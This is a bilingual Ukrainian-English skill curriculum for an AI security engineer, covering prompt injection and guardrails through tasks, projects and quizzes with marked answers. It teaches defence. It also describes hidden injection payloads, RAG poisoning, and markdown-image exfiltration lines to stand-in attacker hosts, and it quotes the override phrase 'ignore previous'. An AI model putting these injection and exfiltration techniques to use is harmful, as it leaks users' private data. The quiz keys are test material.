# AI Security Engineer

uk: AI Security Engineer
en: AI Security Engineer
order: 5

## Summary

uk: Захищає LLM-застосунки й агентів від prompt injection, jailbreaks, витоку даних і небезпечних дій: проєктує межі довіри, guardrails і обробку персональних даних. Відповідає за моделювання загроз, red teaming і за те, щоб знайдені вразливості закривалися й не поверталися в production.
en: Protects LLM applications and agents from prompt injection, jailbreaks, data leaks and unsafe actions: designs trust boundaries, guardrails and the handling of personal data. Owns threat modelling, red teaming, and making sure found vulnerabilities get fixed and do not come back in production.

## Targets

| Skill | Middle | Senior |
| --- | --- | --- |
| python | 3 | 4 |
| backend-api | 3 | 4 |
| sql-postgres | 2 | 3 |
| llm-basics | 2 | 3 |
| llm-apis | 3 | 4 |
| prompt-engineering | 3 | 4 |
| structured-output | 2 | 3 |
| tool-calling | 3 | 4 |
| agent-architecture | 2 | 3 |
| mcp | 1 | 3 |
| rag-pipelines | 1 | 2 |
| eval-design | 2 | 3 |
| llm-observability | 1 | 2 |
| ai-governance | 1 | 3 |
| prompt-injection | 3 | 4 |
| guardrails | 3 | 4 |
| llm-data-privacy | 3 | 4 |
| red-teaming | 2 | 4 |
| testing | 2 | 3 |
| docker-ci | 2 | 3 |
| ai-system-design | 2 | 3 |
| algorithms | 2 | 3 |
| interview-prep | 3 | 4 |

## Skill: prompt-injection

uk: Prompt injection
en: Prompt injection
requires: tool-calling

### Description

uk: Direct та indirect prompt injection: через документи, вебсторінки, листи, результати tools і документи, знайдені retrieval у RAG. Чому LLM не розділяє інструкції й дані, lethal trifecta (приватні дані, недовірений вміст, канал назовні), exfiltration через markdown-зображення й посилання. Захисти: spotlighting, instruction hierarchy, least privilege, підтвердження дій і архітектурні патерни на кшталт dual LLM, plan-then-execute та CaMeL.
en: Direct and indirect prompt injection: through documents, web pages, emails, tool results and documents surfaced by retrieval in RAG. Why an LLM does not separate instructions from data, the lethal trifecta (private data, untrusted content, an outbound channel), and exfiltration through markdown images and links. Defences: spotlighting, instruction hierarchy, least privilege, action confirmation, and architectural patterns such as dual LLM, plan-then-execute and CaMeL.

### Sources

- [OWASP: LLM01 Prompt Injection](https://genai.owasp.org/llmrisk/llm01-prompt-injection/)
- [Greshake et al.: Not what you've signed up for (indirect prompt injection)](https://arxiv.org/abs/2302.12173)
- [Simon Willison: The lethal trifecta for AI agents](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- [Hines et al.: Defending Against Indirect Prompt Injection Attacks With Spotlighting](https://arxiv.org/abs/2403.14720)
- [Beurer-Kellner et al.: Design Patterns for Securing LLM Agents against Prompt Injections](https://arxiv.org/abs/2506.08837)
- [Debenedetti et al.: Defeating Prompt Injections by Design (CaMeL)](https://arxiv.org/abs/2503.18813)

### Tasks

- uk: Зібрати тестовий стенд: endpoint підсумовування документів і 20+ payloads, захованих у документах різними способами (прихований HTML-текст, alt-текст, виноски, метадані PDF), з canary-ціллю (вивести унікальний рядок). Автоматично рахувати attack success rate (ASR) для кожного способу.
  en: Build a test bench: a document-summarisation endpoint and 20+ payloads hidden in documents in different ways (hidden HTML text, alt text, footnotes, PDF metadata), with a canary goal (output a unique string). Compute the attack success rate (ASR) per hiding method automatically.
- uk: Відтворити exfiltration через markdown-зображення: injection змушує модель вивести `![](https://attacker.local/?d=...)` з даними з контексту, а локальний HTTP-сервер фіксує запит. Закрити канал allowlist доменів для зображень і посилань під час рендерингу й показати, що запиту більше немає.
  en: Reproduce exfiltration through a markdown image: an injection makes the model output `![](https://attacker.local/?d=...)` with data from the context, and a local HTTP server records the request. Close the channel with a domain allowlist for images and links at render time and show the request no longer happens.
- uk: Реалізувати spotlighting для недовіреного тексту (delimiting, datamarking і base64-encoding) і порівняти на стенді ASR і якість підсумків з базовим варіантом без захисту.
  en: Implement spotlighting for untrusted text (delimiting, datamarking and base64 encoding) and compare ASR and summary quality on the bench against an undefended baseline.
- uk: Додати в індекс RAG-сервісу «отруєний» документ, насичений формулюваннями цільових запитів, і показати, що він потрапляє в top-k і змінює відповідь. Додати рівні довіри джерел у metadata чанків і заборонити чанкам з недовірених джерел потрапляти в контекст агента з tools, що мають побічні ефекти.
  en: Add a "poisoned" document saturated with the wording of target queries to a RAG service's index, and show that it reaches the top-k and changes the answer. Add source trust levels to chunk metadata and keep chunks from untrusted sources out of the context of an agent whose tools have side effects.
- uk: Скласти для свого агента таблицю tools з трьома позначками (доступ до приватних даних, читання недовіреного вмісту, канал назовні), знайти сценарії, де в одній сесії збігаються всі три, і прибрати одну ногу trifecta для кожного з них.
  en: Build a table of your agent's tools with three flags (access to private data, reading untrusted content, an outbound channel), find the flows where all three meet in one session, and remove one leg of the trifecta for each of them.
- uk: Реалізувати патерн dual LLM: привілейована модель планує tool calls лише з запиту користувача, а карантинна обробляє недовірений вміст і повертає значення в типізовані змінні, які привілейована модель бачить лише як посилання. Порівняти на стенді ASR атак на перехоплення дій до і після.
  en: Implement the dual LLM pattern: a privileged model plans tool calls from the user request only, while a quarantined model processes untrusted content and returns values into typed variables the privileged model sees only as references. Compare ASR of action-hijacking attacks on the bench before and after.

### Project

uk: Захищений асистент, що читає пошту й документи та має tools з побічними ефектами (відправка листа, створення задачі): (1) стенд з 50+ injection payloads через три канали (документи, вебсторінки, результати tools) видає звіт ASR по каналах і типах цілей; (2) жодна атака зі стенду не призводить до дії з побічним ефектом без підтвердження користувача, що перевіряється автоматичним тестом; (3) у UI не рендеряться зображення й посилання поза allowlist доменів; (4) якість на 30 звичайних задачах виміряна до і після захистів, а втрата задокументована.
en: A hardened assistant that reads email and documents and has tools with side effects (sending an email, creating a task): (1) a bench of 50+ injection payloads through three channels (documents, web pages, tool results) produces an ASR report by channel and goal type; (2) no attack from the bench leads to a side-effecting action without user confirmation, checked by an automated test; (3) the UI renders no images or links outside a domain allowlist; (4) quality on 30 ordinary tasks is measured before and after the defences, and the loss is documented.

### Quiz: basic

#### 1

uk: Чому prompt injection не вдається закрити так само надійно, як SQL injection?
en: Why can prompt injection not be closed as reliably as SQL injection?

- [ ] uk: Бо провайдери досі не додали у свої API екранування спецсимволів у тексті
  en: Because providers have not yet added escaping of special characters to their APIs
- [ ] uk: Бо атаки працюють лише на моделях без safety-навчання
  en: Because the attacks only work on models without safety training
- [x] uk: Бо інструкції й дані потрапляють у модель одним потоком токенів
  en: Because instructions and data reach the model as one stream of tokens
- [ ] uk: Бо для LLM не існує способу передати текст як окремий параметр
  en: Because there is no way to pass text to an LLM as a separate parameter

why.uk: Для SQL є parameterized queries, які гарантовано відокремлюють код від даних. У LLM будь-який текст у контексті може бути сприйнятий як інструкція, тож захист будується на зменшенні ризику й обмеженні наслідків, а не на гарантії.
why.en: SQL has parameterized queries that guarantee code is kept apart from data. In an LLM any text in the context can be taken as an instruction, so defences reduce risk and limit consequences rather than guarantee safety.

#### 2

uk: З яких трьох умов складається lethal trifecta, за якої injection може викрасти дані?
en: Which three conditions make up the lethal trifecta under which an injection can steal data?

- [x] uk: Доступ до приватних даних, недовірений вміст і канал назовні
  en: Access to private data, untrusted content and an outbound channel
- [ ] uk: Великий context window, високий `temperature` і streaming
  en: A large context window, a high `temperature` and streaming
- [ ] uk: Без `system` prompt, анонімні користувачі й повне логування
  en: No `system` prompt, anonymous users and full request logging
- [ ] uk: Fine-tuned модель, публічний API і відсутність rate limits
  en: A fine-tuned model, a public API and no rate limits

why.uk: Якщо агент читає недовірений вміст, має доступ до приватних даних і може щось надіслати назовні, injection здатна вкрасти ці дані. Прибравши хоч одну ногу, ви закриваєте цей клас атак.
why.en: If an agent reads untrusted content, has access to private data and can send something out, an injection can steal that data. Removing any one leg closes this class of attack.

#### 3

uk: Асистент без жодних tools вивів у чат markdown `![](https://evil.example/?q=...)` з даними з розмови. Як дані потрапили до атакувальника?
en: An assistant with no tools at all output markdown `![](https://evil.example/?q=...)` with data from the conversation. How did the data reach the attacker?

- [ ] uk: Модель сама зробила HTTP-запит під час генерації відповіді
  en: The model made the HTTP request itself while generating the reply
- [ ] uk: Провайдер переслав вміст розмови за адресою з відповіді
  en: The provider forwarded the conversation to the address in the reply
- [ ] uk: Ніяк: без tools модель не може передати дані назовні
  en: It did not: without tools the model cannot send data out
- [x] uk: Клієнт відрендерив зображення, надіславши дані в URL
  en: The client rendered the image, sending the data in its URL

why.uk: Рендеринг зображення — це запит від клієнта користувача, тож URL з даними в query string стає каналом exfiltration без жодного tool. Тому рендеринг посилань і зображень обмежують allowlist доменів.
why.en: Rendering an image is a request from the user's client, so a URL with data in the query string becomes an exfiltration channel without any tool. That is why rendering of links and images is restricted to a domain allowlist.

#### 4

uk: Що таке datamarking у підході spotlighting?
en: What is datamarking in the spotlighting approach?

- [ ] uk: Підпис документів ключем, щоб модель перевірила їхнє походження
  en: Signing documents with a key so the model checks their origin
- [x] uk: Маркер між словами недовіреного тексту, що позначає його як дані
  en: A marker between words of untrusted text that flags it as data
- [ ] uk: Позначення в логах запитів, у яких знайдено підозрілий текст
  en: Tagging requests in the logs where suspicious text was found
- [ ] uk: Видалення з документа всіх речень у наказовому способі
  en: Removing every sentence in the imperative mood from a document

why.uk: Datamarking перемежовує недовірений текст спеціальним маркером, а `system` prompt пояснює, що позначений так текст — це лише дані. Це помітно знижує успішність атак, але не усуває їх повністю.
why.en: Datamarking interleaves untrusted text with a special marker, and the `system` prompt explains that text marked this way is data only. It noticeably lowers attack success, but does not eliminate it.

#### 5

uk: Чим prompt injection відрізняється від jailbreak?
en: How does prompt injection differ from a jailbreak?

- [ ] uk: Jailbreak можливий лише в чат-інтерфейсах, а injection — лише в агентах з tools
  en: A jailbreak is only possible in chat interfaces, and injection only in agents with tools
- [ ] uk: Це синоніми: обидва терміни означають один і той самий обхід safety-навчання
  en: They are synonyms: both terms mean the very same bypass of safety training
- [ ] uk: Injection потребує доступу до ваг моделі, а jailbreak працює і без нього
  en: Injection needs access to the model weights, while a jailbreak works without it
- [x] uk: Injection перехоплює інструкції застосунку, jailbreak — safety моделі
  en: Injection hijacks the app's instructions, a jailbreak the model's safety

why.uk: Jailbreak намагається змусити модель порушити її власні safety-обмеження. Injection використовує те, що застосунок змішує свої інструкції з недовіреним вводом, і перехоплює поведінку саме цього застосунку; на практиці атаки можуть поєднувати обидва.
why.en: A jailbreak tries to make the model break its own safety constraints. Injection exploits the app mixing its instructions with untrusted input and hijacks the behaviour of that application; in practice an attack can combine both.

#### 6

uk: Навіщо атакувальник наповнює «отруєну» сторінку внутрішньої wiki типовими формулюваннями запитів користувачів?
en: Why does an attacker fill a "poisoned" internal wiki page with typical wording of user queries?

- [x] uk: Щоб retrieval підняв сторінку в контекст саме на цільових запитах
  en: So that retrieval pulls the page into the context on the target queries
- [ ] uk: Щоб сторінка пройшла перевірку на дублікати під час ingestion
  en: So that the page passes the duplicate check during ingestion
- [ ] uk: Щоб модель довше генерувала відповідь і перевищила ліміт
  en: So that the model generates longer and exceeds the limit
- [ ] uk: Щоб сторінка отримала вищий пріоритет, ніж інструкції в `system` prompt
  en: So that the page gets a higher priority than the instructions in the `system` prompt

why.uk: Indirect injection у RAG спрацьовує лише тоді, коли документ потрапляє в контекст. Тому атакувальник оптимізує його під retrieval, і будь-хто з правом редагувати проіндексоване джерело стає потенційним автором інструкцій.
why.en: Indirect injection in RAG only works when the document reaches the context. So the attacker optimises it for retrieval, and anyone who can edit an indexed source becomes a potential author of instructions.

#### 7

uk: Чим indirect prompt injection відрізняється від direct?
en: How does indirect prompt injection differ from direct?

- [ ] uk: Indirect працює лише проти моделей без system prompt
  en: Indirect works only against models without a system prompt
- [x] uk: Інструкції приходять у даних, які читає модель, а не від користувача
  en: The instructions arrive in data the model reads, not from the user
- [ ] uk: Indirect потребує доступу до ваг моделі, а direct — ні
  en: Indirect requires access to the model weights, direct does not
- [ ] uk: Indirect виконується повільніше, бо проходить через кілька запитів
  en: Indirect runs slower, because it passes through several requests

why.uk: При direct injection атакує сам користувач у своєму повідомленні. При indirect інструкції сховані в документі, вебсторінці, листі чи результаті tool, тож атакувати може третя сторона, а жертвою стає легітимний користувач.
why.en: In direct injection the user attacks in their own message. In indirect injection the instructions are hidden in a document, web page, email or tool result, so a third party can attack and a legitimate user becomes the victim.

### Quiz: advanced

#### 1

uk: Команда пропонує захистити агента з tool `refund_payment` класифікатором injection, який ловить 99% атак з публічного датасету. Ваша оцінка?
en: A team proposes protecting an agent that has a `refund_payment` tool with an injection classifier that catches 99% of attacks from a public dataset. Your assessment?

- [ ] uk: Достатньо, бо 99% перевищує типовий поріг для production
  en: Enough, because 99% exceeds the typical production threshold
- [x] uk: Лише як один шар: шукатимуть саме той 1%, тож шкоду обмежує архітектура
  en: Only as one layer: attackers hunt for that 1%, so architecture caps the damage
- [ ] uk: Недостатньо: класифікатор треба донавчити до 100% на цьому датасеті
  en: Not enough: the classifier must be trained further to 100% on that dataset
- [ ] uk: Достатньо, якщо додатково поставити `temperature` = 0 для агента
  en: Enough, as long as the agent also runs with `temperature` = 0

why.uk: У безпеці 99% на відомих атаках — слабка гарантія, бо адаптивний атакувальник підбирає саме обхід. Класифікатор корисний як шар, але дії з грошима мають обмежувати права, ліміти й підтвердження, а не ймовірнісний фільтр.
why.en: In security, 99% on known attacks is a weak guarantee, because an adaptive attacker searches for exactly the bypass. A classifier is useful as a layer, but actions involving money must be limited by permissions, caps and confirmation rather than a probabilistic filter.

#### 2

uk: У дизайні dual LLM привілейована модель ніколи не бачить недовіреного тексту. Який ризик лишається?
en: In a dual LLM design the privileged model never sees untrusted text. Which risk remains?

- [ ] uk: Ніякого: патерн повністю закриває prompt injection
  en: None: the pattern closes prompt injection completely
- [ ] uk: Привілейована модель усе одно може прочитати вміст змінних напряму з памʼяті
  en: The privileged model can still read the contents of the variables directly from memory
- [ ] uk: Карантинна модель може сама викликати tools з побічними ефектами
  en: The quarantined model can call side-effecting tools on its own
- [x] uk: Injection може підмінити значення, які потім ідуть в аргументи tools
  en: An injection can alter extracted values that then flow into tool arguments

why.uk: Потік керування захищений, але потік даних — ні: якщо IBAN чи адресат витягнуто з недовіреного листа, injection може його підмінити. Тому CaMeL додає до значень capabilities і перевіряє політики перед кожним викликом tool.
why.en: The control flow is protected but the data flow is not: if an IBAN or a recipient is extracted from an untrusted email, an injection can replace it. That is why CaMeL attaches capabilities to values and checks policies before each tool call.

#### 3

uk: Coding-агент читає issues публічного репозиторію і має GitHub-токен із записом у всі приватні репозиторії компанії. Яке виправлення найсуттєвіше?
en: A coding agent reads issues of a public repository and has a GitHub token with write access to all of the company's private repositories. Which fix matters most?

- [x] uk: Звузити токен до одного репозиторію, потрібного цій сесії
  en: Scope the token to the single repository this session needs
- [ ] uk: Додати в `system` prompt заборону виконувати інструкції з тексту issues
  en: Add a `system` prompt rule forbidding instructions from issue text
- [ ] uk: Перевіряти текст issues регулярними виразами на фразу «ignore previous»
  en: Check issue text with regular expressions for the phrase "ignore previous"
- [ ] uk: Перейти на модель більшого розміру, яка краще розпізнає маніпуляції
  en: Switch to a larger model that is better at recognising manipulation

why.uk: Тут повна trifecta: публічні issues — недовірений вміст, приватні репозиторії — дані, а коміти й PR — канал назовні. Звуження прав токена прибирає ногу trifecta детерміновано, а prompt-правила й фільтри лише знижують ймовірність.
why.en: This is a full trifecta: public issues are untrusted content, private repositories are the data, and commits and PRs are the outbound channel. Narrowing the token's scope removes a leg deterministically, while prompt rules and filters only lower the probability.

#### 4

uk: Щоб зупинити injection, команда вмикає підтвердження користувачем для кожного tool call агента, включно з читанням. Що з цим не так?
en: To stop injection, a team requires user confirmation for every agent tool call, reading included. What is wrong with this?

- [ ] uk: Підтвердження марне, бо модель може сама натиснути «Approve» за людину
  en: Confirmation is useless, because the model can click "Approve" itself
- [ ] uk: Підтвердження заборонені для агентів специфікацією MCP
  en: Confirmations are forbidden for agents by the MCP specification
- [x] uk: Втома: підтвердження тиснуть не читаючи, лишити їх для дій з наслідками
  en: Fatigue: people approve without reading; keep it for consequential actions
- [ ] uk: Нічого, це найнадійніший захист і його варто лишити як є
  en: Nothing, it is the most robust defence and should stay as is

why.uk: Коли підтверджень десятки, користувачі погоджуються автоматично, і захист зникає. Підтвердження мають бути рідкісними, для незворотних дій, з показом точних аргументів, а решту покривають детерміновані політики й мінімальні права.
why.en: When there are dozens of confirmations, users approve automatically and the protection disappears. Confirmations should be rare, reserved for irreversible actions and show the exact arguments, with deterministic policies and least privilege covering the rest.

## Skill: guardrails

uk: Guardrails
en: Guardrails
requires: structured-output, prompt-injection

### Description

uk: Перевірки до і після моделі: input і output rails, moderation API, класифікатори Llama Guard і Prompt Guard, фреймворки NeMo Guardrails і Guardrails AI. Пороги по категоріях, precision і false positive rate, latency (паралельний запуск, каскад від дешевого класифікатора до LLM), перевірки під час streaming, fail-open чи fail-closed. Безпечна обробка output: санітизація перед рендерингом, валідація перед SQL, shell чи HTTP. Межі повноважень tools проти excessive agency: серверна авторизація кожного виклику з ідентичністю користувача й tenant із сесії, мінімальні права, ліміти кроків і витрат; секрети тримаються поза prompts і результатами tools та не потрапляють у відповіді.
en: Checks before and after the model: input and output rails, moderation APIs, the Llama Guard and Prompt Guard classifiers, and the NeMo Guardrails and Guardrails AI frameworks. Per-category thresholds, precision and false positive rate, latency (parallel execution, a cascade from a cheap classifier to an LLM), checks during streaming, fail-open versus fail-closed. Safe output handling: sanitising before rendering, validating before SQL, shell or HTTP. Tool permission boundaries against excessive agency: server-side authorization of every call with the user identity and tenant taken from the session, least privilege, step and spend limits; secrets are kept out of prompts and tool results and never reach responses.

### Sources

- [OpenAI: Moderation](https://developers.openai.com/api/docs/guides/moderation)
- [Inan et al.: Llama Guard](https://arxiv.org/abs/2312.06674)
- [Meta: Llama Prompt Guard 2 model card](https://huggingface.co/meta-llama/Llama-Prompt-Guard-2-86M)
- [NVIDIA: NeMo Guardrails overview](https://docs.nvidia.com/nemo/guardrails/about-nemo-guardrails-library/overview)
- [Guardrails AI](https://github.com/guardrails-ai/guardrails)
- [OWASP: LLM05 Improper Output Handling](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- [OWASP: LLM06 Excessive Agency](https://genai.owasp.org/llmrisk/llm062025-excessive-agency/)

### Tasks

- uk: Додати до чат-endpoint input-перевірку через OpenAI Moderation API (`omni-moderation-latest`), логувати `category_scores` і замінити загальний прапорець `flagged` власними порогами для кожної категорії.
  en: Add an input check through the OpenAI Moderation API (`omni-moderation-latest`) to a chat endpoint, log the `category_scores`, and replace the overall `flagged` flag with your own threshold per category.
- uk: Запустити Llama Guard локально як output-класифікатор з власною категорією в політиці (наприклад, «персональні фінансові поради»), розмітити 100 відповідей і порахувати precision, recall і false positive rate.
  en: Run Llama Guard locally as an output classifier with a custom category in its policy (for example, "personal financial advice"), label 100 responses, and compute precision, recall and false positive rate.
- uk: Запускати input rail паралельно з основною генерацією через `asyncio` і скасовувати генерацію при блокуванні. Заміряти додану p50 і p95 latency порівняно з послідовним варіантом і кількість змарнованих токенів.
  en: Run the input rail in parallel with the main generation using `asyncio` and cancel the generation on a block. Measure the added p50 and p95 latency against the sequential variant, and the number of wasted tokens.
- uk: Реалізувати output rail для streaming: буферизувати відповідь по реченнях, перевіряти кожен фрагмент до показу і при порушенні обривати потік із заміною повідомлення. Покрити тестом відповідь, яка порушує політику посередині.
  en: Implement an output rail for streaming: buffer the response by sentence, check each chunk before showing it, and on a violation cut the stream and replace the message. Cover with a test a response that violates the policy halfway through.
- uk: Безпечно рендерити відповідь моделі у вебінтерфейсі: markdown без сирого HTML, санітизація, allowlist для посилань і зображень. Написати тести, де модель повертає XSS-payload і `javascript:`-посилання.
  en: Render model output safely in a web UI: markdown without raw HTML, sanitisation, an allowlist for links and images. Write tests where the model returns an XSS payload and a `javascript:` link.
- uk: Налаштувати NeMo Guardrails (`config.yml` з self check input і output та topical rail на Colang) для бота підтримки й перевірити на 20 запитах поза темою і 20 звичайних, скільки з них заблоковано помилково.
  en: Configure NeMo Guardrails (`config.yml` with self check input and output and a topical rail in Colang) for a support bot, and check on 20 off-topic and 20 ordinary requests how many are blocked by mistake.
- uk: Додати серверну авторизацію у виконавець tools: `user_id` і `tenant_id` беруться із сесії, а не з аргументів моделі, і кожен виклик перевіряє права; тест: виклик з `customer_id` іншого tenant відхиляється, навіть коли модель його «попросила».
  en: Add server-side authorization to the tool executor: `user_id` and `tenant_id` come from the session, not from model arguments, and every call checks permissions; test: a call with another tenant's `customer_id` is rejected even when the model "asked" for it.
- uk: Прибрати секрети з контексту моделі: API-ключі лише в коді tools і secret manager, а output rail шукає у відповідях шаблони ключів і токенів та блокує їх; перевірити тестом з ключем, підкинутим у результат tool.
  en: Keep secrets out of the model context: API keys live only in tool code and a secret manager, and an output rail scans responses for key and token patterns and blocks them; test it with a key planted in a tool result.

### Project

uk: Guardrail-шар як middleware для LLM-сервісу: (1) набір input і output rails налаштовується для кожного route конфігом, а кожне рішення логується з назвою rail, score, рішенням і latency; (2) на розміченому наборі з 200+ прикладів (шкідливі, звичайні, пограничні) звіт показує precision, recall і false positive rate для кожного rail; (3) input rails додають не більше 150 ms до p95 latency завдяки паралельному запуску, що підтверджено заміром; (4) для кожного rail задано fail-open або fail-closed на випадок timeout класифікатора, і обидві поведінки покриті тестами.
en: A guardrail layer as middleware for an LLM service: (1) the set of input and output rails is configured per route, and every decision is logged with the rail name, score, verdict and latency; (2) on a labelled set of 200+ examples (harmful, ordinary, borderline) a report shows precision, recall and false positive rate per rail; (3) input rails add no more than 150 ms to p95 latency thanks to parallel execution, confirmed by measurement; (4) each rail is set to fail-open or fail-closed on a classifier timeout, and both behaviours are covered by tests.

### Quiz: basic

#### 1

uk: Яку проблему може зловити лише output rail, а input rail — ні?
en: Which problem can only an output rail catch, not an input rail?

- [ ] uk: Запит користувача містить образливу лексику
  en: The user's request contains offensive language
- [x] uk: На звичайний запит модель видала чужі персональні дані
  en: The model returned someone else's personal data to an ordinary request
- [ ] uk: Користувач надіслав запит, довший за ліміт context window обраної моделі
  en: The user sent a request longer than the context window limit of the chosen model
- [ ] uk: Користувач просить модель ігнорувати попередні інструкції
  en: The user asks the model to ignore previous instructions

why.uk: Input rail бачить лише запит, тож проблему, яка виникла під час генерації з безневинного запиту, він не помітить. Витік PII, `system` prompt чи небажаний вміст у відповіді ловлять перевірки output.
why.en: An input rail sees only the request, so it will not notice a problem that appears during generation from an innocent request. Leaks of PII, the `system` prompt or unwanted content in a response are caught by output checks.

#### 2

uk: Навіщо використовувати `category_scores` з Moderation API замість поля `flagged`?
en: Why use `category_scores` from the Moderation API instead of the `flagged` field?

- [ ] uk: Бо `flagged` повертається лише для зображень
  en: Because `flagged` is returned only for images
- [ ] uk: Бо `category_scores` безкоштовні, а `flagged` тарифікується
  en: Because `category_scores` are free and `flagged` is billed
- [ ] uk: Бо поле `flagged` оновлюється із затримкою в кілька хвилин після запиту
  en: Because `flagged` is updated with a delay of several minutes
- [x] uk: Щоб задати власні пороги для кожної категорії під свій домен
  en: To set your own threshold per category for your domain

why.uk: `flagged` відображає пороги провайдера, які можуть не відповідати вашій аудиторії: медичному сервісу потрібні інші межі для self-harm, ніж ігровому чату. Scores дають змогу налаштувати пороги й рахувати precision на власних даних.
why.en: `flagged` reflects the provider's thresholds, which may not fit your audience: a medical service needs different limits for self-harm than a gaming chat. Scores let you tune thresholds and measure precision on your own data.

#### 3

uk: Що таке Llama Guard?
en: What is Llama Guard?

- [x] uk: LLM-класифікатор prompts і відповідей за таксономією ризиків
  en: An LLM classifier of prompts and replies against a risk taxonomy
- [ ] uk: Бібліотека регулярних виразів для відомих jailbreak-фраз
  en: A library of regular expressions for known jailbreak phrases
- [ ] uk: Режим Llama, у якому модель відмовляє на шкідливі запити
  en: A mode of Llama models in which they refuse harmful requests
- [ ] uk: Proxy-сервер, що шифрує трафік до LLM-провайдерів
  en: A proxy server that encrypts traffic to LLM providers

why.uk: Llama Guard — окрема модель-класифікатор: на вхід отримує розмову й політику з категоріями, на вихід дає `safe` або `unsafe` з порушеними категоріями. Політику можна змінювати під свої правила.
why.en: Llama Guard is a separate classifier model: it takes a conversation and a policy with categories as input and outputs `safe` or `unsafe` with the violated categories. The policy can be adapted to your own rules.

#### 4

uk: Input rail запускається паралельно з генерацією відповіді. Яка ціна такого рішення?
en: The input rail runs in parallel with generating the answer. What does this choice cost?

- [ ] uk: Rail перестає бачити текст запиту користувача
  en: The rail can no longer see the user's request text
- [ ] uk: Генерацію неможливо скасувати після старту
  en: The generation cannot be cancelled once started
- [x] uk: Змарновані токени заблокованих запитів і показ лише після вердикту
  en: Wasted tokens on blocked requests, and display only after the verdict
- [ ] uk: Rail і генерація мусять використовувати ту саму модель і той самий API-ключ
  en: The rail and the generation must run on the same model and API key

why.uk: Паралельний запуск ховає latency перевірки, але за заблоковані запити ви вже заплатили за частину генерації. І користувач не має побачити жодного токена, доки rail не пропустив запит.
why.en: Running in parallel hides the check's latency, but for blocked requests you have already paid for part of the generation. And the user must not see a single token until the rail has passed the request.

#### 5

uk: Фронтенд вставляє відповідь моделі в сторінку через `innerHTML`. Що це за ризик?
en: The frontend inserts the model's reply into the page through `innerHTML`. What kind of risk is this?

- [x] uk: XSS: output моделі — недовірений ввід, його треба санітизувати
  en: XSS: model output is untrusted input and must be sanitised
- [ ] uk: Ніякого, бо модель генерує лише простий текст без розмітки
  en: None, because the model only ever outputs plain text
- [ ] uk: Лише проблема продуктивності для дуже довгих відповідей
  en: Only a performance problem when the replies are very long
- [ ] uk: Ризик є лише тоді, коли модель запущена локально
  en: There is a risk only when the model runs locally

why.uk: Через injection чи просто помилку модель може повернути `<script>` або шкідливий атрибут. OWASP називає це improper output handling: output LLM обробляють як будь-який недовірений ввід перед HTML, SQL чи shell.
why.en: Through injection or a plain mistake the model may return `<script>` or a malicious attribute. OWASP calls this improper output handling: LLM output is treated like any untrusted input before HTML, SQL or a shell.

#### 6

uk: Агент повертає дію через Structured Outputs зі схемою, де `action` — enum з трьох значень. Що це гарантує?
en: An agent returns its action through Structured Outputs with a schema where `action` is an enum of three values. What does this guarantee?

- [ ] uk: Що обрана дія правильна для поточного запиту
  en: That the chosen action is correct for the current request
- [ ] uk: Що injection у вхідних даних ніяк не вплине на вибір дії моделлю
  en: That an injection in the input data cannot affect the model's choice of action
- [ ] uk: Що модель не вигадає значень в інших полях
  en: That the model will not make up values in other fields
- [x] uk: Що значення буде одним із трьох, але не що воно доречне
  en: That the value is one of the three, but not that it is appropriate

why.uk: Схема обмежує форму відповіді й прибирає цілий клас помилок парсингу та непередбачених дій. Але вибір між дозволеними значеннями лишається за моделлю, тож доречність і права перевіряють окремо.
why.en: The schema constrains the shape of the reply and removes a whole class of parsing errors and unexpected actions. But the choice between allowed values remains with the model, so appropriateness and permissions are checked separately.

#### 7

uk: Що в OWASP Top 10 for LLM означає excessive agency?
en: What does excessive agency mean in the OWASP Top 10 for LLM?

- [ ] uk: Модель відповідає надто довго й витрачає забагато токенів
  en: The model answers at far too great a length and spends too many tokens
- [x] uk: Агент має зайві tools, права чи автономію для шкідливих дій
  en: The agent has excess tools, permissions or autonomy for harmful acts
- [ ] uk: Модель відмовляється виконувати безпечні запити користувачів
  en: The model refuses to carry out safe user requests
- [ ] uk: Користувач надсилає забагато запитів і перевищує rate limits
  en: A user sends too many requests and exceeds the rate limits

why.uk: Excessive agency (LLM06) — це надмірна функціональність, права чи автономія, через які injection або помилка моделі перетворюються на реальну шкоду. Захист — мінімальний набір tools, мінімальні права від імені користувача й підтвердження людиною для наслідкових дій.
why.en: Excessive agency (LLM06) is excess functionality, permissions or autonomy that turn an injection or a model error into real damage. The defence is a minimal tool set, least privilege acting on the user's behalf, and human approval for consequential actions.

### Quiz: advanced

#### 1

uk: У пікові години класифікатор output rail медичного бота не відповідає вчасно. Як визначити поведінку при timeout?
en: At peak hours the output-rail classifier of a medical bot does not respond in time. How should the behaviour on timeout be decided?

- [ ] uk: Завжди fail-open, бо доступність сервісу важливіша за будь-які перевірки
  en: Always fail open, because service availability matters more than checks
- [ ] uk: Завжди fail-closed для всіх rails без винятку, бо безпека понад усе
  en: Always fail closed for every rail without exception, because safety comes first
- [x] uk: Для кожного rail за ціною пропуску: критичні — closed, решта — open
  en: Per rail, by the cost of a miss: critical ones closed, others open
- [ ] uk: Повторювати виклик класифікатора, доки він не відповість
  en: Retry the classifier call until it responds

why.uk: Однакова політика для всіх rails або ламає сервіс, або пропускає критичні порушення. Де пропуск дорогий (небезпечні медичні поради), краще відмова з поясненням; для дрібних ризиків — пропуск із логом і подальшим review. Нескінченні retries лише подовжують outage.
why.en: One policy for all rails either breaks the service or lets critical violations through. Where a miss is costly (dangerous medical advice), a refusal with an explanation is better; for minor risks, letting it through with a log and later review. Endless retries only prolong the outage.

#### 2

uk: Output rail на великій LLM перевіряє кожну відповідь і подвоїв вартість сервісу. Що зазвичай робити?
en: An output rail built on a large LLM checks every reply and has doubled the service's cost. What is usually done?

- [x] uk: Каскад: дешевий класифікатор для всіх, LLM лише для пограничних
  en: A cascade: a cheap classifier for all, the LLM only for borderline cases
- [ ] uk: Перевіряти випадкові 10% відповідей, а решту пропускати без перевірки
  en: Check a random 10% of replies and let the rest through unchecked
- [ ] uk: Прибрати output rail і покладатися на safety-навчання основної моделі
  en: Drop the output rail and rely on the main model's safety training
- [ ] uk: Перенести перевірку в ту саму генерацію через інструкцію в `system` prompt
  en: Move the check into the same generation through a `system` prompt instruction

why.uk: Більшість відповідей очевидно безпечні, і невеликий класифікатор вирішує їх за мілісекунди. Дорога перевірка потрібна лише там, де класифікатор не впевнений. Вибіркова перевірка пропускає 90% порушень, а самоперевірка в тій самій генерації вразлива до тієї ж injection.
